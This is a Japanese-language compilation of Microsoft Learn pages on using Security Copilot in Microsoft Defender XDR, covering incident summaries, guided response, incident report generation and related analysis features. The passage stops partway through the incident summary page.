これらの AI ツールを使用すると、セキュリティ チームは迅速かつ正確に攻撃調査に対応できます。 攻撃をすぐに理解し、疑わしいファイルやスクリプトをすばやく分析し、攻撃を停止して封じ込めるための適切な軽減策を迅速に評価して適用できます。

##### インシデントをすばやく要約する

複数のアラートを含むインシデントの調査は、困難な作業になる可能性があります。 インシデントをすぐに理解するには、Copilot をタップして[インシデントを要約](https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-m365d-incident-summary)します。 Copilot は、攻撃の概要を作成します。 概要には、攻撃で発生した内容、関与する資産、攻撃のタイムラインを理解するための重要な情報が含まれています。 インシデントのページに移動すると、Copilot によって自動的に概要が作成されます。 また、関連するID、デバイス、IPアドレスなどに関するプロンプトを提案することで、関与している資産や、どのように対処すべきかを理解するのにも役立ちます。

[Image: Microsoft Defender インシデント ページに表示されている Copilot ウィンドウのインシデントの概要カードのスクリーンショット。]

##### ガイド付き対応を通じてインシデントに対するアクションを実行する

インシデントを解決するには、アナリストが攻撃を理解して、適切なソリューションを把握する必要があります。 Copilot は、各インシデントに固有の[ガイド付きの応答](https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-m365d-guided-response)を通じたソリューションをおすすめします。

[Image: Microsoft Defender インシデント ページのガイド付き応答を含む Copilot ウィンドウを強調表示するスクリーンショット。]

##### スクリプト分析を簡単に実行する

ほとんどの攻撃者は、検出と分析を回避するために、攻撃を開始するときに高度なマルウェアに依存しています。 このマルウェアは通常、難読化され、PowerShell のスクリプトまたはコマンド ラインの形式である可能性があります。 Copilot では、すばやく[スクリプトを分析](https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-m365d-script-analysis)し、調査の時間を短縮できます。

[Image: インシデント ページの攻撃ストーリー ビューのスクリプト分析ボタンを強調表示するスクリーンショット。]

##### デバイスの概要を生成する

インシデントに関連するデバイスの調査は複雑になる可能性があります。 デバイスをすばやく評価するために、Copilot は、デバイスのセキュリティ態勢、異常な動作、脆弱なソフトウェアのリスト、関連する Microsoft Intune 情報など、[デバイスの情報を要約](https://learn.microsoft.com/ja-jp/defender-xdr/copilot-in-defender-device-summary)できます。

[Image: Defender の Copilot でのデバイス概要の結果のスクリーンショット。]

##### ファイルを迅速に分析する

Copilot は、[ファイル分析](https://learn.microsoft.com/ja-jp/defender-xdr/copilot-in-defender-file-analysis)を使用して、セキュリティ チームが疑わしいファイルをすばやく評価して理解する上で役立ちます。 Copilot は、検出情報、関連するファイル証明書、API 呼び出しのリスト、ファイル内の文字列などといった、ファイルの概要を提供します。

[Image: [詳細の非表示] オプションが強調表示された Defender の Copilot のファイル分析結果のスクリーンショット。]

##### ID をすぐに調査する

Copilot で [ID の概要](https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-defender-identity-summary) を生成することで、ユーザーのリスクをすばやく評価します。 ユーザーのロールとロールの変更、サインイン動作、サインイン先のデバイス、および関連する連絡先情報に関するコンテキスト化された情報で、ID が危険にさらされているか、疑わしい状況を特定します。

[Image: ユーザーの詳細ウィンドウの [集計] オプションを示すスクリーンショット。]

##### [電子メール エンティティ] ページで電子メールを要約する

Defender for Office 365電子メール調査の場合は、[[電子メール エンティティ\] ページ](https://learn.microsoft.com/ja-jp/defender-office-365/mdo-email-entity-page)の [Security Copilot] ウィンドウを開き、選択したメッセージの AI で作成された概要を生成します。 概要では、電子メール メタデータ、タイムライン イベント、URL、添付ファイルが概要、イベント タイムライン、インジケーターの内訳に統合されます。 エクスペリエンスは、Copilot ペインからユーザーによってトリガーされ、Security Copilot アクセス権を持つユーザーが使用できます。

##### インシデント レポートを効率的に作成する

セキュリティ運用チームは、通常、重要な情報を記録するレポートを作成します。 これらのレポートには、対応アクション、その結果、関係するチーム メンバー、および将来のセキュリティ上の決定に役立つその他の情報が含まれます。 効果的なインシデント レポートには、インシデントの概要、実行されたアクション、および誰がいつどのようなアクションを実行したかが含まれている必要があるため、インシデントの文書化には時間がかかる場合があります。 Copilot [は、インシデントの](https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-m365d-create-incident-report) 概要、対応アクション、チームの関与を統合することで、インシデント レポートを生成します。

[Image: カードの上半分を表示した、インシデント ページ上のインシデント レポート カードのスクリーンショット。]

#### 統合されたエクスペリエンスでインシデントを管理する

[Copilot] タブでは、インシデント関連のアクションが 1 つの統合されたチャット エクスペリエンスに統合されるため、複数のパネルやレイヤーを切り替える必要がなくなります。

[Image: 画面の右上隅にある [Copilot] タブを示すスクリーンショット。]

インシデント の概要を表示したり、推奨事項を取得したり、レポートを生成したりするには、インシデント ページの [ **Copilot** ] タブを選択します。

[Image: [Copilot] タブで使用可能なオプション (インシデントの概要、推奨事項、レポートの生成など) を示すスクリーンショット。]

[ **概要]** を選択してインシデントの概要を生成するか、既に存在する場合は表示します。 同じパネルで要約を閲覧したり、すべてのイベントと関連するプロンプトを操作したりできます。

さまざまなエンティティ (ユーザーやデバイスなど) に対して複数のサマリー要求を並列で実行でき、再生成されない限り結果がキャッシュされます。

[Image: 複数の概要候補がある Copilot の概要パネルを示すスクリーンショット。]

[Image: デバイス ページでの要約要求に応答して、Copilot パネルがデバイスの要約を生成していることを示すスクリーンショット。]

サマリー パネルを閉じると、概要プロセスは停止します。

インシデント チャットは、インシデント間で保持されます。 別のインシデントに切り替えると、チャットは自動的に閉じられますが、Copilot パネルを再度開くと、チャットの履歴が表示されます。 これにより、さまざまなインシデントの概要を比較し、関連するレポートに移動できます。

[Image: Copilot チャットの履歴と、さまざまなインシデントの概要を示すスクリーンショット。]

また、[ **推奨事項** ] を選択して、インシデントを調査して修復する方法の次の手順に関する AI を活用した推奨事項を取得したり、[ **レポート** ] を選択して、概要、タイムライン、関連エンティティなどを含むインシデントの包括的なレポートを生成することもできます。

#### プロのように追求する

Defender の Copilot は、セキュリティ チームが適切な KQL クエリを迅速に構築することで、ネットワーク内の脅威を積極的に探す上で役立ちます。

高度なハンティングを使用するセキュリティ チームは、自然言語の質問をすぐに実行できる KQL クエリに変換するクエリ アシスタントを使用できるようになりました。 クエリ アシスタントは、すぐに実行したり、アナリストのニーズに合わせて調整したりできる KQL クエリを生成することで、時間を節約できます。 詳細については、「[クエリ アシスタント」を参照してください](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-security-copilot-query-assistant)。

[Image: 高度なハンティングにおける Copilot ウィンドウのスクリーンショット。]

#### 関連する脅威インテリジェンスで組織を保護する

セキュリティ組織が最新の脅威インテリジェンスを使用して、情報に基づいた意思決定を行えるようにします。 Copilot は脅威インテリジェンスを統合して要約し、セキュリティ チームが脅威に優先順位を付けて効果的に対応できるようにします。

##### 脅威インテリジェンスの監視

Copilot に、環境に影響を与える関連する脅威の要約、露出レベルに基づく脅威の解決の優先順位付け、または業界を対象にしている可能性のある脅威アクターの検索を依頼します。 [脅威インテリジェンスのSecurity Copilotの](https://learn.microsoft.com/ja-jp/defender-xdr/defender-threat-intelligence#use-microsoft-copilot-in-defender-for-threat-intelligence)詳細をご覧ください。

[Image: Defender の脅威インテリジェンスの [Copilot] ペインのスクリーンショット。]

### Defender の Copilot にアクセスする

Defender で Copilot に確実にアクセスできるようにするには、[Security Copilot購入とライセンスに関する情報を](https://learn.microsoft.com/ja-jp/security-copilot/faq-security-copilot)参照してください。 Security Copilotにアクセスすると、主要な機能がMicrosoft Defender ポータルで使用できるようになります。

### Copilot のサンプル プロンプト

Microsoft Defender ポータルには、いくつかの Copilot 機能を移動して使用するのに役立つサンプル プロンプトがあります。 プロンプトは、これらの機能とそれらを効果的に使用する方法を理解するのに役立つよう設計されています。 ポータルに表示されるプロンプトの例を次に示します。

高度なハンティング プロンプト:

[Image: 高度なハンティング ページで Copilot プロンプトが強調表示されているスクリーンショット。]

脅威インテリジェンスのプロンプト:

[Image: 脅威インテリジェンス ページの Copilot プロンプトを強調表示しているスクリーンショット。]

自然言語プロンプトを使用して、Security Copilotスタンドアロン ポータルで調査を拡張できます。 次に示すのは、推奨事項を含むインシデントを要約するのに役立つプロンプト バーに入力できるサンプル プロンプトです。

- 「 **Summarize incident {incident number}」と入力し、インシデントの概要と推奨事項を生成するための一連の推奨事項で終了** します。
- 「スクリプト **内のインジケーターの評判について何を教えてください」と入力します。悪意がありますか?もしそうなら、なぜ?** スクリプトを分析し、スクリプトに関する詳細を生成します。
- 「 **このメールの要約」と入力し、URL、送信者、添付ファイルなどの主要なインジケーターを一覧表示して、** 選択した電子メール エンティティの概要を生成します。

Copilot でプロンプトを活用すると、その機能を効果的に使いこなせるようになります。 プロンプト バーを使用して、KQL クエリの生成、インシデントの要約、ファイルの分析を行うこともできます。 [効果的なプロンプトのヒントを](https://learn.microsoft.com/ja-jp/copilot/security/prompting-tips)参照してください。 また、事前構築済みのプロンプトブックを使用して Copilot の使用を開始することもできます。 詳細については、「 [Copilot で事前構築済みのプロンプトブックを使用する](https://learn.microsoft.com/ja-jp/copilot/security/using-promptbooks)」を参照してください。

---

### フィードバックの提供

Defender の Copilot のすべての機能には、フィードバックを提供するためのオプションが設けられています。 フィードバックの確認と [提供は、今後の](https://learn.microsoft.com/ja-jp/security-copilot/rai-faqs-security-copilot#what-are-the-limitations-of-security-copilot-how-can-users-minimize-the-impact-of-security-copilots-limitations-when-using-the-system) 対応を改善するのに役立ちます。 フィードバックを提供するには、任意の応答の [ 👍 / 👎 ] ボタンを使用します。

### プライバシーとデータ セキュリティ

Copilot は、管理者が定義した設定に応じて[データ](https://learn.microsoft.com/ja-jp/security-copilot/privacy-data-security#customer-data-and-system-generated-logs)が[保存](https://learn.microsoft.com/ja-jp/security-copilot/privacy-data-security#customer-data-storage-location)、[処理](https://learn.microsoft.com/ja-jp/security-copilot/privacy-data-security#location-for-prompt-evaluation)、[共有](https://learn.microsoft.com/ja-jp/security-copilot/privacy-data-security#customer-data-sharing-preferences)されることで、継続的に進化します。 Microsoft は、Copilot を使用する際に、お客様のデータが常に保護され、安全であることを保証します。 Copilot のプライバシーとデータのセキュリティとの詳細については、「[Copilot におけるプライバシーとデータのセキュリティ](https://learn.microsoft.com/ja-jp/security-copilot/privacy-data-security)」をご覧ください。

### Security Copilotのプラグイン

Copilot では、Microsoft Defender、Defender 脅威インテリジェンス、自然言語などの[プレインストールされた Microsoft プラグイン](https://learn.microsoft.com/ja-jp/security-copilot/manage-plugins#preinstalled-plugins)を KQL に使用して、Microsoft Sentinelプラグインと Defender プラグインを使用して関連情報を生成し、インシデントにより多くのコンテキストを提供し、より正確な結果を生成します。 Copilot で[プラグインが有効](https://learn.microsoft.com/ja-jp/security-copilot/manage-plugins#managing-preinstalled-plugins)になっていることを確認して、関連するデータへのアクセスを許可し、組織内の他の Microsoft サービスから要求されたコンテンツを生成します。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-copilot-m365d-create-incident-report"} -->
## Microsoft Defender の Microsoft Copilot を使用してインシデント レポートを作成する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-m365d-create-incident-report
- Summary: Microsoft Defender の Microsoft Copilot を使用してインシデント レポートを作成します。

Microsoft Defenderポータル内の[Microsoft Security Copilot](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot)は、セキュリティチームがインシデントレポートを迅速に作成するのに役立ちます。 Security Copilotを使えば、数クリックでインシデントレポートを作成できます。

このガイドではインシデントレポートのデータと、Microsoft Defenderポータルの**インシデントレポート生成**機能の使い方を紹介しています。 また、Copilotが生成したインシデントレポートへのフィードバックの方法も説明しています。

### 始める前の準備

インシデントレポート生成にはSecurity Copilotへのプロビジョニングアクセスが必要です。

Security Copilotを初めて使用する場合は、次の記事を読んで理解する必要があります。

- [Security Copilot とは](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot)
- [Security Copilot の使用体験](https://learn.microsoft.com/ja-jp/security-copilot/experiences-security-copilot)
- [Security Copilot の使用を開始する](https://learn.microsoft.com/ja-jp/security-copilot/get-started-security-copilot)
- [Security Copilotでの認証について](https://learn.microsoft.com/ja-jp/security-copilot/authentication)
- [Security Copilotでのプロンプト](https://learn.microsoft.com/ja-jp/security-copilot/prompting-security-copilot)

明確なインシデントレポートは、セキュリティチームやそのマネージャーにとって重要な参照資料です。 しかし、詳細な報告書を書くには時間がかかります。 チームは多くの情報源からデータを収集、整理、要約しなければなりません。 DefenderのCopilotを使えば、ポータル内ですぐに完全なインシデントレポートを作成できます。

[インシデント概要](https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-m365d-incident-summary)はインシデントの概要とその発生経緯を提供しますが、インシデントレポートはMicrosoft SentinelやDefenderで利用可能なさまざまなデータソースからのインシデント情報を統合します。 Copilot によって生成されたインシデント レポートには、アナリスト主導のすべての手順と自動化されたアクション、インシデント対応に関与したアナリスト、およびアナリストからのコメントも含まれます。 セキュリティチームがMicrosoft Sentinel、Defender、またはその両方を使っている場合でも、関連するすべてのインシデントデータが生成されるインシデントレポートに追加されます。

Copilotは自動および手動のアクションに加え、アナリストのコメントやメモからレポートを作成します。 最良の結果を得るためには、 [インシデントレポート作成の推奨](https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-m365d-create-incident-report#recommendations-for-incident-report-creation)事項に従ってください。

### Microsoft DefenderでのSecurity Copilot統合

Security Copilotにアクセスできる場合は、Microsoft Defenderでインシデントレポートを作成できます。

また、Security Copilotのスタンドアロンポータルでもインシデントレポートを作成することができます。 Microsoft Defender XDRプラグインを使用してください。これはプリインストールされており、CopilotをDefenderのインシデントデータに接続します。 [Security Copilotにプレインストールされているプラグイン](https://learn.microsoft.com/ja-jp/security-copilot/manage-plugins#preinstalled-plugins)の詳細を確認します。

### インシデント レポートの主な機能

Defender の Copilot は、次の情報を含むインシデント レポートを作成します:

- 主なインシデント管理アクションのタイムスタンプには以下が含まれます:
    - インシデントの作成と終了
    - インシデントで記録された最初と最後のログ (アナリスト主導か自動かに関係ない)
- インシデント対応に関与するアナリスト
- [インシデント分類](https://learn.microsoft.com/ja-jp/defender-xdr/manage-incidents#specify-the-incidents-classification) (Copilotが要約するアナリストの分類理由を含む)
- 調査と修復のアクション
- インシデント ログでアナリストが記録した推奨事項、未解決の問題、次のステップなどのフォローアップ アクション

報告書には、デバイスの隔離、ユーザーの無効化、メールのソフト削除などの操作が含まれています。 詳細リストは[Microsoft Defender Action Center](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-action-center)をご覧ください。 Copilotが生成したインシデントレポートには、実行された[Microsoft Sentinelプレイブック](https://learn.microsoft.com/ja-jp/azure/sentinel/automate-responses-with-playbooks)も含まれています。 公開APIソースからの[ライブレスポンスコマンド](https://learn.microsoft.com/ja-jp/defender-endpoint/live-response)やアクション、カスタム検出はまだサポートされていません。

すべてのアクションを記録するレポートを生成する前にインシデントを解決してください。 もしインシデントが解決しなければ、報告書には一部の行動しか表示されないかもしれません。

#### インシデント レポートを作成する

Defender の Copilot を使用してインシデント レポートを作成するには、次の手順を実行します:

1. インシデント ページを開きます。 インシデント ページで、**[その他のアクション]** 省略記号 (...) に移動し、**[インシデント レポートの生成]** を選択します。 あるいは、Copilot サイド パネルにあるレポート アイコンを選択することもできます。

    [Image: インシデント ページで生成されたインシデント レポートとレポート アイコン ボタンを強調表示したスクリーンショット。]
2. Copilot がインシデント レポートを作成します。 **[キャンセル]** を選択してレポートの作成を停止し、**[再生成]** を選択してレポートの作成を再開できます。 さらに、エラーが発生した場合はレポートの作成を再開できます。
3. [Copilot] ウィンドウにインシデント レポート カードが表示されます。 生成されるレポートは、Microsoft Defender XDR および Microsoft Sentinel から入手できるインシデント情報によって異なります。 包括的なインシデント レポートを作成するには、 [インシデント レポートの作成に関する推奨事項](https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-m365d-create-incident-report#recommendations-for-incident-report-creation) を参照してください。

    [Image: インシデント ページのインシデント レポート カードのスクリーンショット。カードの上部半分が表示されています。]

    [Image: インシデント ページのインシデント レポート カードのスクリーンショット。カードの下部が表示されています。]
4. インシデント レポート カードの右上にある [その他のアクション] 省略記号 (...) を選択します。 レポートをコピーするには、**[クリップボードにコピー]** を選択してレポートを優先システムに貼り付けるか、**[アクティビティ ログに投稿]** を選択してレポートを Microsoft Defender ポータルのアクティビティ ログに追加するか、**[インシデントを PDF としてエクスポート]** を選択して[インシデント データを PDF にエクスポートします](https://learn.microsoft.com/ja-jp/defender-xdr/manage-incidents#export-incident-data-to-pdf)。 レポートの作成を再開するには、**[再生成]** を選択します。 **Security Copilotで開いて**結果を表示し、Security Copilotスタンドアロン ポータルで使用できる他のプラグインに引き続きアクセスすることもできます。

    [Image: インシデント レポート結果カード内の追加アクションのスクリーンショット。]
5. 生成されたインシデント レポートを確認します。 レポートに関するフィードバックを提供するには、結果の下部にあるフィードバック アイコンを選択します。生成された結果に関するフィードバックの[Image: 送信に使用Defenderフィードバック コントロールのCopilotのスクリーンショット]。

#### インシデント データを PDF にエクスポートする

インシデント データを PDF にエクスポートして、関係者と簡単に共有できるレポートを作成できます。 エクスポートされたインシデント データには、攻撃のストーリー、影響を受けた資産、関連アラート、Copilot からの AI 生成コンテンツ (インシデントの要約やインシデント レポートなど) などの関連情報が含まれます。 インシデントデータをPDFにエクスポートすることで、セキュリティチームはインシデント情報を迅速に共有し、チームメンバーや他の関係者と事後の議論に利用できます。

[インシデント データを PDF にエクスポートする](https://learn.microsoft.com/ja-jp/defender-xdr/manage-incidents#export-incident-data-to-pdf)手順に従って、PDF を生成できます。

#### インシデント レポート作成に関する推奨事項

Copilot が包括的かつ完全なインシデント レポートを生成するようにするために考慮すべき推奨事項をいくつか示します:

- インシデント レポートを生成する前に、インシデントを分類して解決します。
- コメントは必ずMicrosoft Sentinelのアクティビティログまたは[Microsoft Defenderのインシデントアクティビティログ](https://learn.microsoft.com/ja-jp/defender-xdr/manage-incidents#view-the-activity-log-of-an-incident)に書き込み保存し、インシデントレポートにコメントを含めるようにしてください。
- 包括的かつ明確な言語を使用してコメントを記述します。 詳細かつ明確なコメントにより、対応アクションに関するコンテキストがより明確になります。 コメント フィールドにアクセスする方法については、次の手順を参照してください:
    - [Microsoft Defender ポータルでインシデントにコメントを追加する](https://learn.microsoft.com/ja-jp/defender-xdr/manage-incidents#add-comments-to-an-incident)
    - Microsoft Sentinel でインシデントにコメントを追加する
- ServiceNowユーザー向けには、[Microsoft SentinelとServiceNowの双方向同期](https://techcommunity.microsoft.com/t5/microsoft-sentinel-blog/what-s-new-introducing-microsoft-sentinel-solution-for/ba-p/3692840)を有効にして、より堅牢なインシデントデータを取得できます。
- 生成されたインシデント レポートをコピーし、Microsoft Defender ポータルのアクティビティ ログに投稿して、インシデント レポートがインシデント ページに保存されるようにします。

### インシデント レポート作成のサンプル プロンプト

Security Copilotのスタンドアロンポータルでは、以下のプロンプトを使ってインシデントレポートを作成します:

- *Defender インシデント {インシデント ID} のインシデント レポートを生成します。*

ヒント

プロンプトに「***Defender***」という言葉を含めてください。 これにより、Security Copilotは適切な機能を使い、正しい結果を返すことができます。

### フィードバックの提供

あなたのフィードバックはCopilotの改善に役立ちます。 フィードバックを共有するには、Copilotサイドパネルの下部に行き、[Image: フィードバックコントロール内のCopilotスクリーンショットを選んでください。生成された結果へのフィードバックを送信するのに使うDefender]。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-copilot-m365d-guided-response"} -->
## Microsoft Defender の Microsoft Copilot によるガイド付き応答でインシデントをトリアージおよび調査する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-m365d-guided-response
- Summary: Microsoft DefenderのMicrosoft Copilotによって提供されるガイド付き応答を使用して、インシデントのトリアージ、軽減、対応を行います。

[Microsoft Defender](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot) ポータルのMicrosoft Security Copilotは、インシデント対応チームが、ガイド付き応答を使用してインシデントを直ちに解決することをサポートします。 Defender の Copilot は、AI と機械学習機能を使用してインシデントのコンテキストを把握し、以前の調査から学習して適切な対応アクションを生成します。

このガイドでは、ガイド付き応答機能にアクセスする方法と、応答に関するフィードバックの提供方法について説明します。

### 始める前に知っておくこと

Security Copilotを初めて使用する場合は、次の記事を読んで理解する必要があります。

- [Security Copilot とは](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot)
- [Security Copilot の使用体験](https://learn.microsoft.com/ja-jp/security-copilot/experiences-security-copilot)
- [Security Copilot の使用を開始する](https://learn.microsoft.com/ja-jp/security-copilot/get-started-security-copilot)
- [Security Copilotでの認証について](https://learn.microsoft.com/ja-jp/security-copilot/authentication)
- [Security Copilotでのプロンプト](https://learn.microsoft.com/ja-jp/security-copilot/prompting-security-copilot)

Microsoft Defender ポータルのインシデントに応答するには、多くの場合、攻撃を停止するためのポータルの使用可能なアクションに精通している必要があります。 また、新たなインシデント応答者は、インシデントへの応答を開始する場所と方法について異なる考えを持っている可能性があります。 Defender の Copilot のガイド付き応答機能を使用すると、あらゆるレベルのインシデント応答チームが自信を持って迅速に応答アクションを適用し、インシデントを簡単に解決できます。

### Microsoft DefenderでのSecurity Copilot統合

ガイド付き応答は、Security Copilotへのアクセスをプロビジョニングした顧客向けのMicrosoft Defender ポータルで利用できます。

注:

Microsoft Security Copilotでは、インシデントへの対応をより効果的に行うために役立つコンテキストに基づく推奨事項が提供されます。 organizationに独自の推奨ガイドラインがある場合、管理者はそれらを[アップロード](https://learn.microsoft.com/ja-jp/defender-xdr/security-upload-guide)して、ガイド付き応答にorganizationの特定のニーズとポリシーが反映されるようにすることができます。

ガイド付き応答は、Microsoft Defender XDR プラグインを通じてSecurity Copilotスタンドアロン エクスペリエンスでも使用できます。 [Security Copilotにプレインストールされているプラグインの](https://learn.microsoft.com/ja-jp/security-copilot/manage-plugins#preinstalled-plugins)詳細を確認してください。

### 主な機能

ガイド付き応答では、次のカテゴリのアクションが推奨されます。

- トリアージ - インシデントを情報提供、真陽性、または偽陽性に分類するよう推奨します
- 封じ込め - インシデントを封じ込めるための推奨アクションが含まれています
- 調査 - 詳細に調査するための推奨アクションが含まれています
- 修復 - インシデントに関係する特定のエンティティに適用するための推奨応答アクションが含まれています

各カードには、アクションを適用する必要があるエンティティや、アクションが推奨される理由など、推奨されるアクションに関する情報が含まれています。 カードには、[攻撃の中断](https://learn.microsoft.com/ja-jp/defender-xdr/automatic-attack-disruption)や[自動調査への対応](https://learn.microsoft.com/ja-jp/defender-xdr/m365d-autoir)など、自動調査によって推奨されるアクションが実行された場合も強調表示されます。

ガイド付き応答カードは、各カードの利用可能な状態に基づいて並べ替えることができます。 ガイド付き応答を表示するときに、**[状態]** をクリックし、表示する適切な状態を選択することで、特定の状態を選択できます。 既定では、状態に関係なく、すべてのガイド付き応答カードが表示されます。

[Image: [Microsoft Defender インシデント] ページの [Copilot] ウィンドウの応答の状態を示すスクリーンショット。]

ガイド付き応答を使用するには、次の手順を実行します。

1. インシデント ページを開きます。 Copilot は、インシデント ページを開くとガイド付きの応答を自動的に生成します。 インシデント ページの右側に Copilot ウィンドウが表示され、ガイド付き応答カードが表示されます。

    [Image: [Microsoft Defender インシデント] ページのガイド付き応答が表示された [Copilot] ウィンドウを示すスクリーンショット。]
2. 推奨事項を適用する前に各カードを確認します。 各推奨事項で利用可能なオプションを表示するには、応答カードの上部にあるその他のアクションの省略記号 (...) を選択します。 以下にいくつかの例を示します。

    [Image: Copilot サイド パネルのガイド付き応答カードでユーザーが使用できるオプションを示すスクリーンショット。]

    [Image: Microsoft Defender XDRの [Copilot] ウィンドウのオートメーション応答カードでユーザーが使用できるオプションを示すスクリーンショット。]
3. アクションを適用するには、各カードにある目的のアクションを選択します。 各カードのガイド付き応答アクションは、インシデントの種類と関係する特定のエンティティに合わせて調整されます。

    [Image: Microsoft Defenderの [Copilot] ウィンドウのガイド付き応答カードを示すスクリーンショット。]
4. 各応答カードにフィードバックを提供することで、Copilot からの今後の応答を継続的に強化できます。 フィードバックを提供するには、各カードの右下にある [Image: Defender カードの Copilot のフィードバック アイコンを示すフィードバック アイコン [スクリーンショット]] を選択します。

注:

グレー表示されているアクション ボタンは、これらのアクションがアクセス許可によって制限されていることを意味します。 詳細については、[統合ロールベースのアクセス (RBAC) のアクセス許可に関するページを参照](https://learn.microsoft.com/ja-jp/defender-xdr/manage-rbac)してください。

Copilot は、アナリストの調査タスクを高速化するのに役立ちます。 インシデントでユーザー アクティビティの詳細な調査が必要な場合、Copilot はアナリストがユーザーとの通信に使用できるテキストを提案します。 ガイド付き応答カードには、**Teams の連絡先ユーザー**または**クリップボードにコピー**アクションが含まれます。このアクションでは、推奨されるテキストがクリップボードにコピーされます。 アナリストは、テキストをメールや別のコミュニケーション ツールに貼り付けることができます。 アナリストは、[ユーザーの表示] アクションを使用して、 **ユーザー** に関するより多くのコンテキストを取得することもできます。

[Image: ガイド付き応答カードの通信に推奨されるテキストを示すスクリーンショット。]

また、Copilot は、アナリストが追加の分析情報を使用して対応アクションに関するより多くのコンテキストを取得できるようにすることで、インシデント対応チームをサポートしています。 修復の応答の場合、インシデント応答チームは、**[類似したインシデントを表示する]** や **[類似のメールを表示する]** などのオプションを使用して追加情報を表示できます。

**[類似したインシデントを表示する]** アクションは、組織内に現在のインシデントに類似した他のインシデントがある場合に使用できるようになります。 [類似したインシデント] タブには、確認できる類似のインシデントが一覧表示されます。 Microsoft Defender は、機械学習を通じて組織内の類似したインシデントを自動的に識別します。 インシデント応答チームは、これらの類似したインシデントの情報を使用してインシデントを分類し、それらの類似したインシデントで行われたアクションをさらに確認できます。

**[類似のメールを表示する]** アクション (フィッシング インシデントに固有) を使用すると、[高度な追求](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-overview)ページに移動します。このページでは、組織内の類似したメールを一覧表示する KQL クエリが自動的に生成されます。 このインシデントに関連したクエリの自動生成により、インシデント応答チームはインシデントに関連する可能性のある他のメールを詳細に調査しやすくなります。 クエリを確認し、必要に応じて変更できます。

### ガイド付き応答プロンプトのサンプル

Security Copilotスタンドアロン ポータルでは、次のプロンプトを使用してガイド付き応答を生成できます。

- *Defender インシデント {インシデント ID} のガイド付き応答と推奨事項を生成します。*

ヒント

Security Copilot ポータルでガイド付き応答を生成する場合、Microsoft では、ガイド付き応答機能によって結果が確実に提供されるように、プロンプトに ***Defender*** という単語を含めることをお勧めします。

### フィードバックの提供

Microsoft では、機能の継続的な改善に不可欠であるため、Copilot にフィードバックを提供することを強くお勧めします。 フィードバックを提供するには、Copilot サイド パネルの下部に移動し、 [Image: フィードバック アイコン [Defender カードの Copilot のフィードバック アイコンのスクリーンショット]] を選択します。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-copilot-m365d-incident-summary"} -->
## Microsoft Defender の Microsoft Copilot でインシデントを要約する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-m365d-incident-summary
- Summary: Microsoft Defender に組み込まれた Microsoft Copilot を使用してインシデントの概要を生成します。

Microsoft Defenderは[Security Copilot](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot)の機能を適用してインシデントを要約します。 インシデントの概要は、調査タスクを簡略化するためのインパクトのある情報と分析情報を提供します。 調査には多くの場合、時間がかかり、多くの手順が含まれます。

このガイドでは、Defender の Copilot の概要機能にアクセスする方法と、概要に含まれる情報 (フィードバックの提供に関する情報など) について説明します。

### 前提条件

Security Copilotを初めて使用する場合は、次の記事を参照してください。

- [Security Copilot とは](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot)
- [Security Copilot の使用体験](https://learn.microsoft.com/ja-jp/security-copilot/experiences-security-copilot)
- [Security Copilot の使用を開始する](https://learn.microsoft.com/ja-jp/security-copilot/get-started-security-copilot)
- [Security Copilotでの認証について](https://learn.microsoft.com/ja-jp/security-copilot/authentication)
- [Security Copilotでのプロンプト](https://learn.microsoft.com/ja-jp/security-copilot/prompting-security-copilot)

インシデント対応者は、Defenderの相関機能とSecurity CopilotのAI搭載のデータ処理・文脈化を通じて、適切なコンテキストにアクセスし、インシデントを調査・修復することができます。 インシデントの概要により、応答者は、調査に役立つ重要な情報をすばやく取得します。

### Microsoft DefenderでのSecurity Copilot統合

インシデントの概要機能は、Security Copilotへのプロビジョニングされたアクセス権を持つお客様向けのMicrosoft Defender ポータルで使用できます。

インシデントの概要機能は、Microsoft Defender XDR プラグインを介してSecurity Copilotスタンドアロン エクスペリエンスでも使用できます。 Microsoft Defender XDR プラグインの詳細については、[Security Copilotにプレインストールされているプラグインを](https://learn.microsoft.com/ja-jp/security-copilot/manage-plugins#preinstalled-plugins)参照してください。

### インシデントの概要コンテンツ

最大 100 件のアラートを含むインシデントは、1 つのインシデントの概要にまとめることができます。 データの可用性に応じて、インシデントの概要には次の情報が含まれます。

- 攻撃が開始された日時。
- 攻撃が開始されたエンティティまたは資産。
- 攻撃がどのように展開されたかについてのタイムラインの概要。
- 攻撃に関係する資産。
- 侵害インジケーター (IoC)。
- 関連する [脅威アクターの](https://learn.microsoft.com/ja-jp/defender-xdr/microsoft-threat-actor-naming) 名前。
- 最も関連性の高い次の手順に焦点を当て、より深い分析情報を得て、調査を簡略化するための、推奨されるSecurity Copilotプロンプト。

#### インシデントを要約する

Microsoft Defenderでインシデントの概要を表示するには、次の手順に従います。

1. インシデント ページを開きます。 Copilot は、[ **タスク** ] ウィンドウにインシデントの概要を自動的に作成します。 概要の作成を停止するには、[**キャンセル**] を選択します。または、[**再生成**] を選択して作成を再開します。
2. インシデントの概要カードが Copilot ウィンドウに読み込まれます。 カードで生成された概要を確認します。 概要を確認し、その情報を使用してインシデントの調査と対応を行います。

    [Image: [Microsoft Defender インシデント] ページに表示されている [Copilot] ウィンドウのインシデントの概要カードを示すスクリーンショット。]

    ヒント

